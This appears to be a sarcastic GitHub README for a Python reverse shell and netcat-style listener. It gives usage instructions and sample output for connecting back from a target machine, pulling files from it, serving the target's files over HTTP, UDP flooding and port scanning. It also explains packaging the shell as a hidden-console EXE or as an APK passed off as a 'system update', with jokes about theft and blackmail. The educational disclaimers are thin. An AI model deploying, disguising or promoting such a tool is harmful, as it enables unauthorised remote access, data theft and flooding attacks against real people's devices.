# NetCut & Reverse Shell – oh look, another reverse shell

<p align="center">
  <img src="https://img.shields.io/badge/NETCUT--REVERSE_SHELL-REMOTE%20ACCESS%20TOOL-FF4D4D?style=for-the-badge&logo=python&logoColor=white&labelColor=1a1a2e">
</p>

---

## ⚠️ The usual warning (yawn)

**Educational use only.** Your own lab, authorised tests, or "learning".  
Using this on someone else's computer without permission is illegal. Shocking, I know.  
You're responsible, not me. I'm just the idiot who wrote the code.

---

## What is it? (as if you couldn't guess)

A Python reverse shell + netcat‑wannabe listener.  
Run `netcat.py` on your machine, `reverce_shell.py` on the target (yes, I know it's misspelled – deal with it), and get remote shell access. Revolutionary, right?

Also includes:
- File download from target (groundbreaking)
- HTTP server on target (because why not)
- UDP flood simulation (for when you want to pretend you're a hacker)
- Port scanner (so original)
- Local command execution (wow)

Works on Windows, Linux, Android. Even on a toaster if it runs Python.

---

## How it works (brace yourself for complexity)

```
Attacker (netcat.py) ◄── reverse connection ──► Target (reverce_shell.py)
```

You start the listener. Target runs the reverse shell. Target connects back. You type commands, they run on target, output comes to you.  
It's not magic. It's just sockets. Calm down.

---

## Getting started (try not to mess it up)

```bash
git clone https://github.com/omer-devil/netcut-and-reverce_shell.git
cd netcut-and-reverce_shell
# no external deps – just Python standard library, because I'm not a monster
```

### 1. Start listener (attacker machine)

```bash
python netcat.py
```
Default port 4444. You'll see `[+] Waiting for incoming connections...`  
Go grab a coffee. Or cry. Your choice.

### 2. Run reverse shell (target machine)

```bash
python reverce_shell.py
```
It'll connect back. You'll see `reverse_shell>` prompt.  
Congratulations, you're now a script kiddie.

Now type commands on the attacker side. They execute on the target.  
Try not to break anything you don't own.

---

## NetCat standalone tools (because why not)

You can use `netcat.py` by itself for a few things. Because one tool wasn't enough.

| Command | What it does (badly) | Example |
|---------|----------------------|---------|
| `-d <url>` | Download file from URL | `python netcat.py -d https://example.com/file.pdf` |
| `-s <ip>` | Port scan (very creative) | `python netcat.py -s 192.168.1.1` |
| `--udp-flood <ip1,ip2>` | UDP flood (educational, sure) | `python netcat.py --udp-flood 192.168.1.100` |
| `-l <port>` | Start listener (the actual useful thing) | `python netcat.py -l 55555` |
| `-ss <folder>` | Start HTTP server (because 2003 called) | `python netcat.py -ss ./shared` |

During UDP flood, you can use `list`, `kill <target>`, `exit`.  
Don't pretend you're in a movie.

---

## Commands inside reverse shell (the part you'll actually read)

Once connected, these work at the `reverse_shell>` prompt.  
I'll even explain them. You're welcome.

### Command overview (because reading is hard)

| Command | Description | Example |
|:--------|:------------|:--------|
| `l-host` | Execute command on local host (attacker) | `l-host ls` |
| `download` | Steal... I mean, download file from target | `download video.mp4` |
| `server` | Start HTTP server on target (for browser access) | `server 127.0.0.1:468` |
| `target-ip` | Show target IP (revolutionary) | `target-ip` |
| `output_save` | Enable/disable output saving (for the paranoid) | `output_save True` |
| `help` | Show this help message (if you're lost) | `help` |

---

### 1. `l-host` - Local Host Execution

Execute commands on your local machine without sending to target.  
Because sometimes you forget which terminal you're in.

**Syntax:**
```
l-host <command>
```

**Examples:**
```bash
reverse_shell> l-host pwd
/home/attacker/Desktop
# Oh look, you're still on your own machine. Surprise.

reverse_shell> l-host ls -la
total 24
drwxr-xr-x  2 user user 4096 Jan 28 14:32 .
drwxr-xr-x 10 user user 4096 Jan 28 14:30 ..
-rw-r--r--  1 user user  123 Jan 28 14:32 netcat.py

reverse_shell> l-host ipconfig
Windows IP Configuration
Ethernet adapter Ethernet0:
   IPv4 Address: 192.168.1.100
# Yes, that's YOUR IP. Not the target's. Read the command next time.
```

**Use Cases (if you need them):**
- Check local files while pretending to hack someone
- Run local tools without disconnecting (groundbreaking)
- Compare local and remote environments (for the overachievers)

---

### 2. `download` - File Download

Download files from the target machine to your local machine.  
It's like theft, but educational.

**Syntax:**
```
download <filename>
```

**Examples:**
```bash
reverse_shell> download video.mp4
[+] Downloading video.mp4...
[+] File size: 15.2 MB
[+] Download complete: video.mp4 saved to ./downloads/
# Hope it's not something you'll regret.

reverse_shell> download music.mp3
[+] Downloading music.mp3...
[+] File size: 3.4 MB
[+] Download complete: music.mp3 saved to ./downloads/
# Pirate much?

reverse_shell> download report.pdf
[+] Downloading report.pdf...
[+] File size: 245 KB
[+] Download complete: report.pdf saved to ./downloads/
# Boring. But hey, it's your crime.
```

**Supported File Types:**
- Videos (.mp4, .avi, .mkv) – for your "research"
- Music (.mp3, .wav, .flac) – for your mixtape
- Documents (.pdf, .docx, .txt) – for blackmail material
- Images (.jpg, .png, .gif) – memes, probably
- Archives (.zip, .rar, .tar) – because why not
- Apps (.apk, .exe, .deb) – go ahead, infect yourself

**Notes:**
- Files are saved to a `downloads` folder (creative, I know)
- Large files may take time (patience, grasshopper)
- Progress indicator shows download status (fancy)

---

### 3. `server` - HTTP Server

Start an HTTP server on the target machine so you can browse their files like a creep.

**Syntax:**
```
server <IP:PORT>
```

**Examples:**
```bash
reverse_shell> server 127.0.0.1:55555
[+] HTTP Server started on 127.0.0.1:55555
[+] Serving files from current directory
[+] Access at: http://127.0.0.1:55555
# On the target's machine. Not yours. Read carefully.

reverse_shell> server 0.0.0.0:8080
[+] HTTP Server started on 0.0.0.0:8080
[+] Serving files from current directory
[+] Access at: http://<target-ip>:8080
# Now open that in YOUR browser. Magic.
```

**Browser Access (so 1990s):**
```
http://127.0.0.1:55555
─────────────────────────────────
Directory listing:
Documents/
Downloads/
config.json
data.txt
Pictures/
# Ooh, embarrassing vacation photos.
```

**Important Notes (read them or cry later):**
- Only recommended on the same network (unless you like pain)
- Use `0.0.0.0` to bind to all interfaces (if you hate security)
- Access via browser using target's IP address (duh)
- Server runs in background thread (fancy)
- Press Ctrl+C to stop the server (or just pull the plug)

---

### 4. `target-ip` - Show Target IP

Display the IP address of the target machine.  
Because you forgot. Again.

**Syntax:**
```
target-ip [help]
```

**Examples:**
```bash
reverse_shell> target-ip
[+] Target IP Address: 192.168.1.105
# There. Write it down this time.

reverse_shell> target-ip help
[+] target-ip: Shows the target machine's IP address
[+] Usage: target-ip
[+] Optional: target-ip help (shows this message)
# You needed help for this? Really?
```

**Use Cases (if you're still confused):**
- Verify target connection (is it even alive?)
- Use IP for HTTP server access (see above)
- Network troubleshooting (blame the network)

---

### 5. `output_save` - Save Command Output

Enable or disable saving command outputs to a file.  
For when you want to remember your failures.

**Syntax:**
```
output_save <True|False>
```

**Examples:**
```bash
# Start saving output
reverse_shell> output_save True
[+] Output saving enabled
[+] Output will be saved to: command_output.txt
# Now every mistake is documented. Forever.

# Stop saving output
reverse_shell> output_save False
[+] Output saving disabled
# Back to living in denial.
```

**Output File Format (thrilling):**
```
=== Command Output: 2024-01-28 14:32:15 ===
Command: ls -la
Output:
total 24
drwxr-xr-x 2 user user 4096 Jan 28 14:32 .
drwxr-xr-x 3 user user 4096 Jan 28 14:30 ..
-rw-r--r-- 1 user user  123 Jan 28 14:32 file.txt

=== End of Output ===
# Riveting stuff.
```

**Use Cases (if you're boring):**
- Log all commands for later review (so you can cringe)
- Save command results for reporting (to impress your boss)
- Debug and troubleshooting (blame the code)
- Session recording (for the FBI)

---

### 6. `help` - Command Help

Display the complete help message with all available commands.  
Because you clearly didn't read this README.

**Syntax:**
```
help
```

**Example Output (look at the pretty box):**
```
               ╔═══════════════════════════════════════════════════════════════╗
               ║                    NETCUT & REVERSE SHELL                     ║
               ║                         HELP MENU                             ║
               ╠═══════════════════════════════════════════════════════════════╣
               ║                                                               ║
               ║  l-host <command>     : Execute command on local host         ║
               ║  Example: l-host ls                                           ║
               ║                                                               ║
               ║  download <file>      : Download file from target             ║
               ║  Example: download video.mp4                                  ║
               ║                                                               ║
               ║  server <IP:PORT>     : Start HTTP server on target           ║
               ║  Example: server 127.0.0.1:55555                              ║
               ║  Note: Only recommended on same network                       ║
               ║                                                               ║
               ║  target-ip            : Show target IP address                ║
               ║  Example: target-ip                                           ║
               ║                                                               ║
               ║  output_save <T/F>    : Enable/disable output saving          ║
               ║  Example: output_save True                                    ║
               ║                                                               ║
               ║  help                 : Show this help message                ║
               ║                                                               ║
               ╚═══════════════════════════════════════════════════════════════╝
# Yes, I spent time making that box. You're welcome.
```

---

## Converting to EXE or APK (because Python isn't "stealthy" enough)

### To .exe (Windows)

```bash
pip install pyinstaller
pyinstaller --onefile --noconsole reverce_shell.py
# Output in dist/reverce_shell.exe
# Now you can pretend it's a real program.
```

### To .apk (Android)

```bash
pip install buildozer
buildozer init
# edit buildozer.spec (set title, package.name, requirements=python3)
buildozer android debug
# Output in bin/*.apk
# Congratulations, you now have a "system update" app that's totally legit.
```

---

## One more legal thing (because lawyers exist)

You are allowed: authorised pentests, your own lab, "learning" (wink wink).  
You are not allowed: hacking random people, illegal stuff, being a jerk.

No warranty. This code comes with zero guarantees. If it sets your computer on fire, that's your problem.  
I'm not responsible for your bad decisions. You're an adult. Act like one.

---

## Author

Omer Kemal – security researcher with a sarcasm problem.  
[GitHub repo](https://github.com/omer-devil/netcut-and-reverce_shell)

---

<p align="center">
  <sub>© 2023 – for learning, not for being a jerk. Seriously, don't be a jerk.</sub>
</p>
